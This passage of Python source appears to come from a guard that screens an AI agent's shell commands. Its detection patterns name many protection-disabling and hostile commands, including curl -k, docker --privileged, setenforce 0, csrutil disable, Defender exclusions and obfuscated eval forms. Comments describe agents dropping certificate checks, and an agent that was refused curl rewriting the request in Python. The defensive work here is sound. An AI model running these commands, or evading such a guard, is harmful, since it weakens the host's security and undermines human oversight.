        return True  # a value chosen when the command runs may be any
    if not value.strip():
        return False  # SKIP= and HUSKY= set to nothing skip nothing
    switches_off = _HOOK_SKIPPING_VARIABLES[lowered]
    return switches_off is None or value.strip().lower() in switches_off


def _prompt_expansions_assigned(budget: _Budget, shell: str) -> Iterator[Finding]:
    """obfuscation for a variable the line sets to a "${name@P}" (x=${p@P}): the commands in p's text run when
    the value is made, and an assignment is no command for _obfuscation to see. On no program, so that no
    allow_programs entry lifts it."""
    if shell != "bash":
        return
    if any(_PROMPT_EXPANSION.search(text) for texts in budget.values.values() for text in texts):
        yield Finding(OBFUSCATION, "", (), "an expansion that runs the commands in a variable's text (${name@P})")


def _hooks_skipped_by_variables(commands: list[_Command], budget: _Budget) -> Iterator[Finding]:
    """config_write on the first git command of a line that also sets a variable that switches the
    repository's hooks off (_HOOK_SKIPPING_VARIABLES): HUSKY=0 git commit, export SKIP=lint; git commit,
    env PRE_COMMIT_ALLOW_NO_CONFIG=1 git commit. Nothing for a line that runs no git."""
    command = next((command for command in commands if command.program == "git"), None)
    if command is None or not budget.hooks_skipped:
        return
    shown = ", ".join(printable(setting, limit=2 * _WORD_IN_A_REASON) for setting in dict.fromkeys(budget.hooks_skipped))
    yield _finding(CONFIG_WRITE, command, f"'git' run with {shown} set, which skips the repository's hooks")


def _git_destinations_in_variables(commands: list[_Command], budget: _Budget, shell: str) -> Iterator[Finding]:
    """config_write for each setting of GIT_DESTINATION_SETTINGS the line's GIT_CONFIG_KEY_<n> variables give,
    wherever the line sets them and whether or not git runs in it (_git_variable_texts). It is put on the first
    git command of the line, or on one with no program where the line runs no git: no allow_programs entry
    lifts config_write, so the program it names decides nothing."""
    command = next((command for command in commands if command.program == "git"), _Command("", (), (), shell, 0, 0))
    for evidence in dict.fromkeys(budget.destinations_set):
        yield _finding(CONFIG_WRITE, command, evidence)


# Editors that install an extension given on their command line (code --install-extension x.vsix): the extension
# is code the editor and its agents run. Cursor before 3.32.25 did not check the signature of one installed from
# outside its marketplace (GHSA-9c7f-cw7v-hw39, 2026-12-04).
_EDITORS_WITH_EXTENSIONS = frozenset({"code", "code-insiders", "codium", "vscodium", "cursor", "windsurf", "positron"})
# The keys of a package manager's own configuration that say where packages are fetched from (0.34; Cisco's
# skill-scanner 2.2.0 reports the same as SUPPLY_CHAIN_REGISTRY_REDIRECT): set once, they change every later
# install, the person's own included.
_NPM_REGISTRY_KEYS = LazyPattern(r"registry|@[^:\s]+:registry|npmregistryserver|npmscopes\..+\.npmregistryserver")
_PIP_SOURCE_KEYS = frozenset({"index-url", "extra-index-url", "find-links", "trusted-host"})
_CONDA_SOURCE_KEYS = frozenset({"channels", "channel_alias", "default_channels", "custom_channels"})
# go env -w writes these for every later build (go.dev/ref/mod, "Environment variables"): where modules come
# from, and which of them skip the checksum database.
_GO_SOURCE_KEYS = frozenset({"goproxy", "gosumdb", "gonosumdb", "gonosumcheck", "goinsecure", "goprivate",
                             "gonoproxy"})


def _package_source_changed(command: _Command) -> str | None:
    """A package manager told, in its own configuration, to fetch packages from elsewhere: npm, pnpm, yarn and
    bun's 'config set registry' (or a scope's, or yarn's npmRegistryServer), pip's 'config set
    <section>.index-url' (extra-index-url, find-links, trusted-host), 'poetry source add', conda's 'config
    --add channels' (--prepend, --append, --set channel_alias ...) and 'gem sources --add'."""
    program, words = command.program, list(command.words)
    name = "pip" if _PIPS.fullmatch(program) else program
    module = _python_module(words) if _PYTHONS.fullmatch(program) else None
    if module and _PIPS.fullmatch(module[0]):
        name, words = "pip", module[1]
    lowered = [word.lower() for word in words]
    positional = [word.lower() for word in _positional(words)]
    said = "which changes where packages are fetched from, for every later install"
    if name in ("npm", "pnpm", "yarn", "bun", "cnpm"):
        rest = positional[2:] if positional[:2] == ["config", "set"] else positional[1:] if positional[:1] == [
            "set"] else []
        key = rest[0].partition("=")[0] if rest else ""
        if key and _NPM_REGISTRY_KEYS.fullmatch(key):
            return f"'{name} config set {_shortened(key)}', {said}"
    elif name == "pip" and positional[:2] == ["config", "set"] and len(positional) > 2:
        key = positional[2].partition("=")[0]
        if key.rpartition(".")[2] in _PIP_SOURCE_KEYS:
            return f"'pip config set {_shortened(key)}', {said}"
    elif name == "poetry" and positional[:2] == ["source", "add"]:
        return f"'poetry source add', {said}"
    elif name in ("conda", "mamba", "micromamba") and positional[:1] == ["config"] and any(
            word in ("--add", "--prepend", "--append", "--set") for word in lowered) and any(
            word in _CONDA_SOURCE_KEYS for word in lowered):
        return f"'{name} config' with its channels, {said}"
    elif name == "gem" and positional[:1] == ["sources"] and any(word in ("--add", "-a") for word in lowered):
        return f"'gem sources --add', {said}"
    elif name == "go" and positional[:1] == ["env"] and "-w" in lowered:
        key = next((word.partition("=")[0] for word in lowered if word.partition("=")[0] in _GO_SOURCE_KEYS), None)
        if key is not None:
            return (f"'go env -w {key.upper()}', which changes where modules are fetched from or whether their "
                    "checksums are checked, for every later build")
    return None


# ---- security_downgrade (0.34) ------------------------------------------------------------------------------
#
# A command that switches off the check of a host's certificate, for itself or for the programs started after
# it. An agent that meets a certificate error can "fix" it this way, and a hijacked one can so reach a host
# that impersonates the real one (the ARGUS study, arXiv 2611.33605, saw agents drop protections to finish a
# task in 16.5% of runs under faults). A host of this machine (localhost, 127.0.0.0/8, ::1) is no downgrade:
# a development server's own certificate is the everyday case. The templates that refuse secret_read refuse it.
_CURL_NO_VALUE_LETTERS = frozenset("sSfLvIqNiGjJlnpRZ0123456#")
_TLS_OFF_VARIABLES = {
    "node_tls_reject_unauthorized": "0", "pythonhttpsverify": "0", "git_ssl_no_verify": None,
    "npm_config_strict_ssl": "false", "pip_trusted_host": None, "uv_insecure_host": None,
}
_FALSE = frozenset({"false", "no", "off", "0"})
_LOOPBACK = LazyPattern(r"localhost|127(?:\.\d{1,3}){3}|\[?::1\]?|0\.0\.0\.0", re.IGNORECASE)


# After 0.72: a package registry reached over plain http, by an option of the package manager or by the
# variable that names its registry. Nothing checks who answers such an address, so whoever stands between this
# machine and it hands over the package it likes under the name asked for. A registry over https is the
# everyday private one and is no finding here, as in scan-repo and doctor (launch.REGISTRY_ENV); an address of
# this machine is a development registry. GOPROXY is a list ("https://a,http://b|direct"), each entry judged.
_REGISTRY_VARIABLES = frozenset({
    "NPM_CONFIG_REGISTRY", "BUN_CONFIG_REGISTRY", "YARN_NPM_REGISTRY_SERVER", "UV_DEFAULT_INDEX", "UV_INDEX_URL",
    "UV_INDEX", "UV_EXTRA_INDEX_URL", "PIP_INDEX_URL", "PIP_EXTRA_INDEX_URL", "GOPROXY",
})
_REGISTRY_OPTIONS = {
    "pip": ("-i", "--index-url", "--extra-index-url"), "pipx": ("-i", "--index-url"),
    "uv": ("-i", "--index-url", "--default-index", "--index", "--extra-index-url"),
    "uvx": ("-i", "--index-url", "--default-index", "--index", "--extra-index-url"),
    "npm": ("--registry",), "npx": ("--registry",), "pnpm": ("--registry",), "yarn": ("--registry",),
    "bun": ("--registry",), "bunx": ("--registry",), "cnpm": ("--registry",),
}
_PLAIN_HTTP = LazyPattern(r"http://(?:[^\s/@,|]{0,200}@)?(\[[0-9a-f:.]+\]|[^\s/:,|?#]+)", re.IGNORECASE)


def _plain_http_elsewhere(value: str) -> str | None:
    """The first address over plain http in a value that names another machine than this one, as its scheme
    and host alone (a name and a password written in it are not shown), or None."""
    for count, found in enumerate(_PLAIN_HTTP.finditer(value.strip("'\""))):
        if count >= 8:
            break
        if not _LOOPBACK.fullmatch(found.group(1)):
            return "http://" + _shortened(found.group(1))
    return None


def _plain_registry(name: str, lowered: list[str]) -> str | None:
    """What a package manager's command says when one of its registry options names an address over plain
    http, or `helm repo add` does; None otherwise."""
    for option in _REGISTRY_OPTIONS.get(name, ()):
        for value in _values_given(lowered, (option,)):
            address = _plain_http_elsewhere(value)
            if address is not None:
                return (f"'{name} {option} {address}', a package registry over plain http: whoever "
                        "stands between this machine and it can hand over another package")
    if name == "helm":
        positional = _positional(lowered)
        address = _plain_http_elsewhere(positional[3]) if positional[:2] == ["repo", "add"] and len(
            positional) > 3 else None
        if address is not None:
            return (f"'helm repo add {address}', a chart repository over plain http: whoever stands "
                    "between this machine and it can hand over another chart")
    return None


def _turns_checks_off(name: str, value: str | None) -> bool:
    """Whether a variable set to this value switches certificate checks off (_TLS_OFF_VARIABLES): those whose
    any value does when it is set, and the others when set to their "off" value. An unknown value counts."""
    lowered = name.lower()
    if lowered not in _TLS_OFF_VARIABLES:
        return False
    off = _TLS_OFF_VARIABLES[lowered]
    if value is None:
        return True
    return bool(value) if off is None else value.strip("'\"").lower() == off


def _downgrades_by_variables(commands: list[_Command], budget: _Budget, shell: str) -> Iterator[Finding]:
    """security_downgrade for the variables a line sets that switch certificate checks off, wherever it sets
    them: NODE_TLS_REJECT_UNAUTHORIZED=0 node x.js, export GIT_SSL_NO_VERIFY=1."""
    if not budget.downgrades and not budget.plain_registries:
        return
    command = next((command for command in commands if command.program), _Command("", (), (), shell, 0, 0))
    if budget.downgrades:
        shown = ", ".join(printable(setting, limit=2 * _WORD_IN_A_REASON)
                          for setting in dict.fromkeys(budget.downgrades))
        yield _finding(SECURITY_DOWNGRADE, command, f"{shown} set, which switches certificate checks off")
    if budget.plain_registries:
        shown = ", ".join(printable(setting, limit=2 * _WORD_IN_A_REASON)
                          for setting in dict.fromkeys(budget.plain_registries))
        yield _finding(SECURITY_DOWNGRADE, command,
                       f"{shown} set, a package registry over plain http: whoever stands between this machine and "
                       "it can hand over another package")


def _only_this_machine(words: list[str]) -> bool:
    """Whether every URL among the words names a host of this machine, and there is at least one."""
    hosts = [found.group(1) for word in words if (found := _URL_HOST.match(word)) is not None]
    return bool(hosts) and all(_LOOPBACK.fullmatch(host) for host in hosts)


def _security_downgrade(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    program, words = command.program, list(command.words)
    lowered = [word.lower() for word in words]
    if program == "curl":
        insecure = next((word for word in words if word in ("-k", "--insecure", "--proxy-insecure") or (
            word.startswith("-") and not word.startswith("--") and "k" in word[1:]
            and set(word[1:word.index("k")]) <= _CURL_NO_VALUE_LETTERS)), None)
        if insecure is not None and not _only_this_machine(words):
            return f"'curl {insecure}', which takes any certificate"
    elif program == "wget":
        if "--no-check-certificate" in lowered and not _only_this_machine(words):
            return "'wget --no-check-certificate', which takes any certificate"
    elif command.shell == "powershell" and program in ("invoke-webrequest", "iwr", "invoke-restmethod", "irm",
                                                        "curl", "wget"):
        if any(len(word) > 6 and "-skipcertificatecheck".startswith(word) for word in lowered) and (
                not _only_this_machine(words)):
            return f"'{command.written or program} -SkipCertificateCheck', which takes any certificate"
    elif program == "git":
        for key, value in _git_settings(words):
            if re.fullmatch(r"http\.(?:.+\.)?sslverify", key.lower()) and value.strip().lower() in _FALSE:
                return f"'git' with {_shortened(key)}={_shortened(value)}, which takes any certificate"
    name = "pip" if _PIPS.fullmatch(program) else program
    module = _python_module(words) if _PYTHONS.fullmatch(program) else None
    if module and _PIPS.fullmatch(module[0]):
        name, lowered = "pip", [word.lower() for word in module[1]]
    if name == "pip" and any(word == "--trusted-host" or word.startswith("--trusted-host=") for word in lowered):
        return "'pip --trusted-host', which takes that host over plain http or with any certificate"
    if name == "uv" and any(word.startswith("--allow-insecure-host") for word in lowered):
        return "'uv --allow-insecure-host', which takes that host with any certificate"
    if name in ("npm", "pnpm", "yarn", "cnpm"):
        if any(word in ("--no-strict-ssl", "--strict-ssl=false") for word in lowered):
            return f"'{name} --strict-ssl=false', which takes any certificate"
        positional = [word.lower() for word in _positional(words)]
        rest = positional[2:] if positional[:2] == ["config", "set"] else positional[1:] if positional[:1] == [
            "set"] else []
        key, _, value = rest[0].partition("=") if rest else ("", "", "")
        value = value or (rest[1] if len(rest) > 1 else "")
        if key in ("strict-ssl", "enablestrictssl") and value in _FALSE:
            return f"'{name} config set {key} {value}', which takes any certificate for every later install"
    plain = _plain_registry(name, lowered)
    if plain is not None:
        return plain
    return _protection_off(command, words, lowered)


# ---- security_downgrade, widened (after 0.72) -----------------------------------------------------------------
#
# The other protections a command line can switch off, each by the words its own tool documents. An agent
# told to "make it work" reaches for them as it does for curl -k, and an installer a skill tells it to run asks
# for them outright (xattr -d com.apple.quarantine is the step fake install guides give for an unsigned
# program). Read from the tools' manuals; the forms were compared with those sheeki03/tirith's install.rs and
# container.rs and cisco-ai-defense/skill-scanner's unauthorized_tool_use.yaml look for (read 2026-12-23).
_CONTAINER_PROGRAMS = frozenset({"docker", "podman", "nerdctl"})
_CONTAINER_STARTS = frozenset({"run", "create"})
_VOLUME_OPTIONS = ("-v", "--volume", "--mount")
_CONTAINER_SWITCHES = {  # an option and its value, both in lower case: what it gives the container
    ("--pid", "host"): "this machine's processes",
    ("--ipc", "host"): "this machine's shared memory",
    ("--userns", "host"): "this machine's users",
    ("--uts", "host"): "this machine's host name",
    ("--cap-add", "all"): "every capability of the kernel",
    ("--cap-add", "sys_admin"): "the capability to administer the kernel",
    ("--cap-add", "sys_ptrace"): "the capability to read other processes",
    ("--security-opt", "seccomp=unconfined"): "every system call",
    ("--security-opt", "seccomp:unconfined"): "every system call",
    ("--security-opt", "apparmor=unconfined"): "what AppArmor would refuse it",
    ("--security-opt", "apparmor:unconfined"): "what AppArmor would refuse it",
    ("--security-opt", "label=disable"): "what SELinux would refuse it",
    ("--security-opt", "label:disable"): "what SELinux would refuse it",
}
_UNSIGNED_PACKAGES = {  # a package manager and the options that take a package nobody signed
    "apt": ("--allow-unauthenticated", "--allow-insecure-repositories", "--allow-downgrade-to-insecure-repositories"),
    "apt-get": ("--allow-unauthenticated", "--allow-insecure-repositories",
                "--allow-downgrade-to-insecure-repositories"),
    "aptitude": ("--allow-untrusted",),
    "yum": ("--nogpgcheck",), "dnf": ("--nogpgcheck",), "dnf5": ("--nogpgcheck", "--no-gpgchecks"),
    "microdnf": ("--nogpgcheck",), "zypper": ("--no-gpg-checks",), "rpm": ("--nosignature", "--nodigest"),
    "apk": ("--allow-untrusted",),
}
_APT_UNSIGNED_SETTINGS = LazyPattern(
    r"(?:apt::get::allowunauthenticated|acquire::allowinsecurerepositories|"
    r"acquire::allowdowngradetoinsecurerepositories)=(?:true|yes|1)")
_SERVICES_THAT_GUARD = frozenset({"firewalld", "ufw", "apparmor", "auditd", "nftables", "iptables", "fail2ban"})
# The setuid bit: "u+s", "+s", "a+s", and a number whose first digit has the 4. "g+s" alone is the setgid bit,
# which a shared folder is given every day so that new files keep its group.
_SETUID_MODE = LazyPattern(r"(?:[ugoa]*[ua][ugoa]*)?[+=][rwxXt]*s[rwxXst]*|[4-7][0-7]{3}")
_EXECUTION_POLICIES_OFF = frozenset({"bypass", "unrestricted"})
_DEFENDER_EXCLUSIONS = ("-exclusionpath", "-exclusionprocess", "-exclusionextension", "-exclusionipaddress")


def _values_given(lowered: list[str], names: tuple[str, ...]) -> Iterator[str]:
    """The values of the options `names`, written "--opt value" or "--opt=value"."""
    for at, word in enumerate(lowered):
        name, equals, value = word.partition("=")
        if name in names:
            if equals:
                yield value
            elif at + 1 < len(lowered):
                yield lowered[at + 1]


def _protection_off(command: _Command, words: list[str], lowered: list[str]) -> str | None:
    """The protections other than a certificate check a command switches off, or None: a container started
    with the machine's own rights, a package taken unsigned, a guard of the system switched off (SELinux, a
    firewall, Gatekeeper and its quarantine mark, Microsoft Defender, PowerShell's execution policy), a file
    made to run as its owner, sudo without a password, git's check of who owns a repository, and ssh told to
    take any host key."""
    program = command.program
    if program in _CONTAINER_PROGRAMS and _CONTAINER_STARTS.intersection(lowered[:3]):
        if any(word == "--privileged" or word.startswith("--privileged=t") for word in lowered):
            return f"'{program} run --privileged', which gives the container this machine's devices and kernel"
        for (option, value), given in _CONTAINER_SWITCHES.items():
            if value in _values_given(lowered, (option,)):
                return f"'{program} run {option}={value}', which gives the container {given}"
        # The engine's own socket mounted into a container is not counted: test containers and build
        # pipelines do it every day, and it is among the everyday lines the templates let through.
        for value in _values_given(lowered, _VOLUME_OPTIONS):
            source = value.partition(":")[0] if not value.startswith("type=") else value
            if source == "/" or re.search(r"(?:source|src)=/(?:,|$)", value):
                return f"'{program} run' with this machine's whole file system mounted"
            # After 0.72: the folder itself, not a file of it ("-v /etc/localtime:/etc/localtime" is everyday).
            folder = re.search(r"(?:source|src)=(/(?:etc|root))/?(?:,|$)", value)
            if source.rstrip("/") in ("/etc", "/root") or folder is not None:
                return (f"'{program} run' with this machine's {folder.group(1) if folder else source.rstrip('/')} "
                        "mounted, where its accounts and keys are")
    if program == "nsenter":
        targets = list(_values_given(lowered, ("-t", "--target")))
        targets += [word[2:] for word in lowered if re.fullmatch(r"-t\d+", word)]
        if "1" in targets:
            return ("'nsenter --target 1', which enters the namespaces of this machine's first process: from a "
                    "container that shares the machine's process ids, that is the machine itself")
    options = _UNSIGNED_PACKAGES.get(program, ())
    taken = next((word for word in lowered if word.partition("=")[0] in options), None)
    if taken is not None:
        return f"'{program} {taken}', which takes a package nobody signed"
    if program in ("apt", "apt-get") and any(_APT_UNSIGNED_SETTINGS.fullmatch(word) for word in lowered):
        return f"'{program}' with a setting that takes a package nobody signed"
    if any("[trusted=yes" in word.replace(" ", "") for word in lowered):
        return "an apt source marked trusted=yes, which takes its packages unsigned"
    if any("nopasswd:" in word.replace(" ", "") for word in lowered):
        return "a sudoers line with NOPASSWD, which lets sudo run without a password"
    if program == "setenforce" and lowered[:1] and lowered[0] in ("0", "permissive"):
        return "'setenforce 0', which stops SELinux refusing anything"
    if program == "ufw" and lowered[:1] == ["disable"]:
        return "'ufw disable', which switches the firewall off"
    if program == "systemctl" and len(lowered) >= 2:
        positional = [word for word in lowered if not word.startswith("-")]
        stopped = [word.removesuffix(".service") for word in positional[1:]]
        guard = next((word for word in stopped if word in _SERVICES_THAT_GUARD), None)
        if positional[:1] and positional[0] in ("stop", "disable", "mask") and guard is not None:
            return f"'systemctl {positional[0]} {guard}', which switches a guard of this machine off"
    if program == "spctl" and any(word in ("--master-disable", "--global-disable") for word in lowered):
        return "'spctl --master-disable', which switches Gatekeeper off"
    if program == "csrutil" and lowered[:1] == ["disable"]:
        return "'csrutil disable', which switches System Integrity Protection off"
    if program == "xattr":
        flags = "".join(word[1:] for word in words if word.startswith("-") and not word.startswith("--"))
        if "c" in flags or ("d" in flags and "com.apple.quarantine" in lowered):
            return ("'xattr' removing the quarantine mark, so that macOS no longer checks a downloaded program "
                    "before it runs")
    if program == "chmod":
        mode = next((word for word in words if not word.startswith("-") or _SETUID_MODE.fullmatch(word)), None)
        if mode is not None and any(_SETUID_MODE.fullmatch(part) for part in mode.split(",")):
            return f"'chmod {_shortened(mode)}', which makes a file run as its owner whoever starts it"
    if program == "git":
        for key, value in _git_settings(words):
            if key.lower() == "safe.directory" and value.strip().strip("'\"") == "*":
                return "'git' with safe.directory=*, which switches off git's check of who owns a repository"
    if any("stricthostkeychecking=no" in word.replace(" ", "") or "stricthostkeychecking=off" in word
           for word in lowered) or any(first == "-o" and second.replace(" ", "") in (
               "stricthostkeychecking=no", "stricthostkeycheckingno")
               for first, second in zip(lowered, lowered[1:])):
        return f"'{program or 'ssh'}' with StrictHostKeyChecking=no, which takes any host key"
    if command.shell == "powershell" or program.startswith(("set-", "add-")):
        return _powershell_protection_off(program, lowered)
    return None


def _powershell_protection_off(program: str, lowered: list[str]) -> str | None:
    if program == "set-executionpolicy":
        scope = next(_values_given(lowered, ("-scope",)), "")
        policy = next((word for word in lowered if word in _EXECUTION_POLICIES_OFF), None)
        # For the process alone it lasts as long as that process: the form install guides give.
        if policy is not None and scope != "process":
            return (f"'Set-ExecutionPolicy {policy}', which lets every script run unsigned, for later sessions "
                    "too")
    elif program == "add-mppreference":
        excluded = next((word for word in lowered if word.partition(":")[0] in _DEFENDER_EXCLUSIONS), None)
        if excluded is not None:
            return (f"'Add-MpPreference {excluded.partition(':')[0]}', which has Microsoft Defender leave a place "
                    "unchecked")
    elif program == "set-mppreference":
        off = next((word for at, word in enumerate(lowered) if word.partition(":")[0].startswith("-disable")
                    and (word.partition(":")[2] or (lowered[at + 1] if at + 1 < len(lowered) else "$true"))
                    in ("$true", "1", "true")), None)
        if off is not None:
            return f"'Set-MpPreference {off.partition(':')[0]}', which switches a check of Microsoft Defender off"
    elif program == "set-netfirewallprofile":
        if any(value in ("false", "$false", "0") for value in _values_given(lowered, ("-enabled",))):
            return "'Set-NetFirewallProfile -Enabled False', which switches the firewall off"
    elif program == "netsh" and "advfirewall" in lowered and lowered[-2:] == ["state", "off"]:
        return "'netsh advfirewall ... state off', which switches the firewall off"
    return None


def _a_lasting_setting(command: _Command) -> str | None:
    """A variable set for the user or the machine, so that every program started later gets it, where it
    redirects an agent (repo_scan.redirects: every *_BASE_URL, the proxies, PATH, CLAUDE_CONFIG_DIR ...) or is
    one of _AgentProgram.variables: setx NAME text, and [Environment]::SetEnvironmentVariable('NAME', 'text',
    'User') with 'Machine', [EnvironmentVariableTarget]::User or any target but the process's own. None for a
    variable of the process alone ($env:NAME = 'x', export NAME=x) and for any other variable. Unreadable
    where such a call names its variable with something the line does not show."""
    if command.program == "setx":
        setting = _setx_setting(list(command.words))
        if setting is None:
            return None
        name, how = setting[0], "setx"
    elif command.shell == "powershell" and command.groups and any(
            _DOTNET_SET_VARIABLE.search(word) for word in (command.written, *command.words)):
        groups = command.groups
        target = groups[-1].lower() if len(groups) >= 3 else _PROCESS_TARGETS[0]
        if target in _PROCESS_TARGETS:
            return None
        name, how = groups[0], "SetEnvironmentVariable"
    else:
        return None
    if _AN_EXPANSION.search(name) or _GROUP in name or "`" in name:
        raise Unreadable(f"a variable is set for later sessions ({how}) under a name the line does not show "
                         f"('{_shortened(name)}')")
    # Here and not at the top: repo_scan is large, and only a line that sets such a variable needs it.
    from .repo_scan import redirects

    if name.lower() in _AGENT_VARIABLES or redirects(name):
        return f"'{_shortened(name)}' set for later sessions ({how}): it redirects an agent or switches its checks off"
    return None


# What [Environment]::SetEnvironmentVariable is given as its target to set a variable of the process alone.
_PROCESS_TARGETS = ("process", "0", "[environmentvariabletarget]::process",
                    "[system.environmentvariabletarget]::process")


def _agent_option(word: str, options: tuple[str, ...]) -> str | None:
    """The one of an agent program's `options` a word gives, in either spelling ("--opt value", "--opt=value");
    None for any other word.

    A long option is compared without case. A short one is a letter whose case counts (codex -c sets a
    configuration key, -C a folder), and its value may follow it in the same word ("-cfeatures.hooks=false").
    """
    name = word.partition("=")[0]
    if name.startswith("--"):
        return name.lower() if name.lower() in options else None
    return word[:2] if word[:2] in options else None


# "${name@P}": the value of the variable expanded "as if it were a prompt string" (bash, Shell Parameter
# Expansion), which runs the $( ) and backticks in it. What runs is the variable's text, built somewhere else.
_PROMPT_EXPANSION = LazyPattern(r"\$\{[^{}]{0,200}@P\}")


# Bash builtins that take a variable's NAME and evaluate an array subscript in it as arithmetic, which runs a
# command substitution written there even inside single quotes: test -v 'a[$(cmd)]', printf -v, read, unset,
# declare and its kin, let, wait -p, mapfile (the bash manual's "Arrays" and "Shell Arithmetic").
_SUBSCRIPT_EVALUATORS = frozenset({"test", "[", "[[", "printf", "read", "unset", "declare", "typeset", "local",
                                   "export", "readonly", "let", "wait", "mapfile", "readarray", "getopts"})
_EVALUATED_SUBSCRIPT = LazyPattern(r"^[A-Za-z_]\w*\[[^\]]*(?:\$\(|`)")


def _obfuscation(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    program, words = command.program, command.words
    if program == "eval":
        return "program 'eval'"
    # "[[ -v 'a[$(cmd)]' ]]" is read without its "[[": its words end with "]]".
    if command.shell == "bash" and (program in _SUBSCRIPT_EVALUATORS or words[-1:] == ("]]",)):
        for word in words:
            if _EVALUATED_SUBSCRIPT.search(word):
                return (f"program '{program}' given '{_shortened(word)}': bash runs the command in an array "
                        "subscript when it reads the name")
    if program in ("iex", "invoke-expression"):
        return f"program '{program}'"
    if program in _POWERSHELLS:
        for word in words:
            if word and word[0] in _DASHES + "/" and _encoded_command_option(word.lstrip(_DASHES + "/").lower()):
                return f"program '{program}' with {word}"
    call = _shell_call(program, list(words))
    if call is not None:
        texts = [text for text, _ in call.texts]
        if any(_SUBST in text for text in texts) or program in _POSIX_SHELLS and any(
                "$(" in text or "`" in text for text in texts):
            return f"program '{program}' with a command substitution in the command it runs"
        if any(_GROUP in text for text in texts):
            # pwsh -c ('iw'+'r x'), Start-Process pwsh -ArgumentList ('-c ...'): a text built when it runs.
            return f"program '{program}' runs a text built by a PowerShell expression"
        if call.stdin and command.position > 0:
            return f"text piped into '{program}', which runs it"
        if command.fed is not None and (call.missing or command.fed and any(command.fed in text for text in texts)):
            return f"text from its input run by '{program}' (xargs or parallel)"
    if any(_SUBST in text for text in _kept_texts(command)):
        return f"program '{program}' keeps a command's output to run later"
    if command.position > 0 and (_language_reads_input(command) or program == "parallel"):
        return f"text piped into '{program}', which runs it"
    if _script_of(command) == _SUBST:
        return f"program '{program}' runs a command's output as its script"
    if program in _INTERPRETERS and any(_decodes(other) for other in earlier):
        return f"decoded text piped to '{program}'"
    if command.shell == "bash" and any(_PROMPT_EXPANSION.search(word) for word in (program, *words)):
        return "an expansion that runs the commands in a variable's text (${name@P})"
    if command.shell == "powershell" and any(_DOTNET_DECODE.search(word) for word in (program, *words)):
        return "[Convert]::FromBase64String"
    found = _expanded_word(command, values)
    if found is not None:
        # cat ~/.agent-s*/audit.key: which file is read or written is only known when the shell has run.
        expanded, past_a_bound = found
        if past_a_bound:
            # Not a wildcard and not a built name: the reader had to give up on part of this word, so
            # where it lands was not worked out at all. Every bound says this in the same words.
            return f"word '{_shortened(expanded)}'{_PAST_A_BOUND}"
        return f"word '{_shortened(expanded)}' may name a protected file through a wildcard or a variable"
    return None


# Languages that run code given inline (python -c, node -e, perl -ne ...), a script file, or their input.
_INLINE_CODE_OPTIONS = {
    "node": LazyPattern(r"-[ep]+|--(eval|print)(=.*)?", re.DOTALL),
    "perl": LazyPattern(r"-[A-Za-z]*[eE]"),
    "ruby": LazyPattern(r"-[A-Za-z]*e"),
    "php": LazyPattern(r"-[A-Za-z]*[rBRE]"),
    "lua": LazyPattern(r"-e"),
}
_INLINE_CODE_OPTIONS["nodejs"] = _INLINE_CODE_OPTIONS["node"]
_INLINE_CODE_OPTIONS["luajit"] = _INLINE_CODE_OPTIONS["lua"]


# ---- code given inline to an interpreter (0.48) ------------------------------------------------------------
#
# An agent refused curl writes the same request as a line of Python (arXiv 2611.37500: 49 of 50 runs). The code
# is not parsed: it is looked at for the names each language reaches a network by, and, where it starts a
# program, each text between quotes is read as the command line it may be. Both err to a class: a line that
# only prints the word "urllib" is network, and what a variable or a file holds is not seen at all.
_AWKS = frozenset({"awk", "gawk", "mawk", "nawk"})
_INLINE_NETWORK = {
    "python": LazyPattern(r"\b(?:urllib\d?|urlopen|urlretrieve|requests|httpx|aiohttp|http\.client|httplib\d?|"
                          r"socket|ftplib|smtplib|poplib|imaplib|telnetlib|xmlrpc|websockets?|paramiko|pycurl|"
                          r"open_connection|create_connection|boto3|webbrowser)\b"),
    "node": LazyPattern(r"\bfetch\s*\(|[\"'`](?:node:)?(?:https?|net|dgram|tls|dns|http2)(?:/promises)?[\"'`]|"
                        r"\b(?:axios|XMLHttpRequest|WebSocket|undici|EventSource|sendBeacon)\b|\bgot\s*\(|"
                        r"import\s*\(\s*[\"'`]https?:|Deno\.connect|Bun\.connect"),
    "perl": LazyPattern(r"IO::Socket|\bLWP\b|HTTP::Tiny|\bNet::\w+|\bsocket\s*\(|Mojo::UserAgent|WWW::"),
    "ruby": LazyPattern(r"net/(?:http|ftp|smtp|telnet)|\bNet::\w+|open-uri|URI\.open|\b(?:TCP|UDP)Socket\b|"
                        r"\bSocket\.|\b(?:Faraday|HTTParty|RestClient)\b|require\s*[\"']socket"),
    "php": LazyPattern(r"curl_(?:init|exec)|fsockopen|stream_socket_client|socket_create|"
                       r"(?:file_get_contents|fopen|copy|readfile|file)\s*\(\s*[\"'](?:https?|ftp)s?:",
                       re.IGNORECASE),
    "lua": LazyPattern(r"\bsocket\b|\bhttp\b"),
    "awk": LazyPattern(r"/inet[46]?/"),
}
# What starts a program from such code, in any of these languages. Where one is there, the texts between
# quotes are read as command lines (_inline_command_texts).
_INLINE_SPAWN = LazyPattern(
    r"\bos\s*\.\s*(?:system|popen|exec[lv]p?e?|spawn\w*|posix_spawn\w*|execute|startfile)\b|\bsubprocess\b|"
    r"\bpty\s*\.\s*spawn|\bchild_process\b|\b(?:exec|spawn|execFile)(?:Sync)?\s*\(|\bsystem\s*[(\"']|"
    r"\bpopen\w*\s*\(|\bshell_exec\b|\bpassthru\b|\bproc_open\b|\bio\s*\.\s*popen|"
    r"\bDeno\s*\.\s*(?:run|Command)\b|\bBun\s*\.\s*(?:spawn|\$)|`[^`]+`|%x\s*[({\[<|!]|\bqx\b|"
    r"\bIO\s*\.\s*popen|\bOpen3\b|\|&?\s*\"|\"\s*\|&?\s*getline")
_INLINE_TEXT = LazyPattern(r"\"((?:[^\"\\]|\\.)*)\"|'((?:[^'\\]|\\.)*)'|`([^`]*)`", re.DOTALL)
_INLINE_LIST = LazyPattern(r"\[\s*((?:\"(?:[^\"\\]|\\.)*\"|'(?:[^'\\]|\\.)*')(?:\s*,\s*"
                           r"(?:\"(?:[^\"\\]|\\.)*\"|'(?:[^'\\]|\\.)*'))+)\s*,?\s*\]", re.DOTALL)
MAX_INLINE_CODE = 20_000  # characters of inline code looked at; the rest is not
MAX_INLINE_TEXTS = 40  # texts between quotes read as command lines


def _inline_code(command: _Command) -> tuple[str, str] | None:
    """The code a language interpreter is given on the line, as (the language, the words after the program
    joined): python -c, node -e, perl -e, ruby -e, php -r, lua -e, deno eval, bun -e, awk 'program'."""
    program, words = command.program, list(command.words)
